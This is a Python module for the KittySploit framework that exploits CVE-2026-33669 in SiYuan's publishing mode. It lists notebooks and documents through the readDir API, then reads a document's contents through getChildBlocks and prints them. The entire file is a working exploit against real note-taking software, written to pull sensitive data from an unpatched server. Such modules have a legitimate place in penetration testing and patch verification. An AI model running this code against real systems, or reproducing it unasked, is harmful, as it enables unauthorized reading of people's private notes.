#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-33669 — SiYuan publishing readDir + getChildBlocks doc read."""

from __future__ import annotations

import json
import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "SiYuan CVE-2026-33669 document read",
        "description": (
            "Enumerates a notebook via readDir then reads block content "
            "with /api/block/getChildBlocks."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-33669"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-33669"],
        "tags": ["siyuan", "disclosure", "cve-2026-33669", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/siyuan_cve_2026_33669_detect"],
            },
        },
    }

    notebook = OptString("", "Notebook id under /data (auto if empty)", required=False)
    doc_id = OptString("", "Document .sy id without extension (auto if empty)", required=False)

    def _post_json(self, path: str, data: dict):
        return self.http_request(
            "POST",
            path,
            headers={"Content-Type": "application/json"},
            data=json.dumps(data),
            allow_redirects=False,
        )

    def run(self):
        notebook = str(self.notebook or "").strip()
        doc_id = str(self.doc_id or "").strip()
        if not notebook:
            root = self._post_json("/api/file/readDir", {"path": "/data"})
            if not root or int(root.status_code or 0) != 200:
                print_error("/data readDir failed")
                return False
            m = re.search(r'"name":"([0-9]{14}-[a-z0-9]{7})"', root.text or "")
            if not m:
                print_error("No notebook id in /data listing")
                return False
            notebook = m.group(1)
        if not doc_id:
            nb = self._post_json("/api/file/readDir", {"path": f"/data/{notebook}"})
            if not nb or int(nb.status_code or 0) != 200:
                print_error("Notebook readDir failed")
                return False
            m = re.search(r'"name":"([0-9]{14}-[a-z0-9]{7})\.sy"', nb.text or "")
            if not m:
                print_error("No .sy document in notebook")
                return False
            doc_id = m.group(1)
        blocks = self._post_json("/api/block/getChildBlocks", {"id": doc_id})
        if not blocks or int(blocks.status_code or 0) != 200:
            print_error("getChildBlocks failed")
            return False
        body = blocks.text or ""
        if '"code":0' not in body or '"content":' not in body:
            print_error("Unexpected block payload")
            return False
        print_success(f"Read SiYuan document {doc_id} (notebook {notebook})")
        print_status(body[:1200])
        self.set_info(
            severity="high",
            cve="CVE-2026-33669",
            notebook=notebook,
            document=doc_id,
        )
        return True